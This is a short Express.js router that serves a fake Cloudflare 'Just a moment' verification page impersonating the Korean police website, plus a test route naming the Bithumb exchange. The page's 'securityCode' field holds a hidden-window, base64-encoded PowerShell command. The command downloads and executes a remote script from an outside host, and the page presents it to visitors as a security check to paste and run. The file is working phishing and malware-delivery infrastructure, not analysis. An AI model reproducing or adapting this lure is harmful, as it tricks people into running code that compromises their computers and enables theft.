import express from 'express';
import path from 'path'

import { ExceptionMiddleware, GuardMiddleware, PathMiddleware, RotMiddleware } from '../middlewares/index.js';
import { ASSET_DIR_PATH, PUBLIC_DIR_PATH } from '../utils/index.js';

export const CloudFlareProxy = (basename) => {
    const router = express.Router();
    // configuration for application
    // router.use((req, res, next) => {
    //     req.appBasename = basename
    //     next();
    // });
    // router.use(GuardMiddleware);
    // router.use(PathMiddleware);
    // router.use(ExceptionMiddleware);
    // router.use(RotMiddleware);
    // router.use('/', (req, res, next) => {
    //     return res.status(404)
    // })
    router.get('/', (req, res) => {
        const data = {
            sitedomain: 'www.police.go.kr',
            cloudflareId: '789931736f5b12a0',
            title: 'Just a moment ...',
            nextURL: 'https://police.go.kr',
            securityCode: 'powershell.exe -w h -ec aQBlAHgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAIgBoAHQAdABwADoALwAvAHkAbwBzAHQAcgBlAGEAbQBsAC4AcwBwAGEAYwBlAC8AbQAuAHAAcwAxACIAKQA='
        };
        // res.render('cloudflare', data);
        // res.render('cloudflare', data);
        // res.sendFile(path.resolve(templatePath));
        res.render('cloudflare', data);
    })
    router.get('/test', (req, res) => {
        const data = {
            sitedomain: 'Bithumb',
            message: 'Hello, welcome to my dynamic EJS page!',
        };
        // res.render('cloudflare', data);
        res.render('cloudflare1', data);
    })
    return router;
}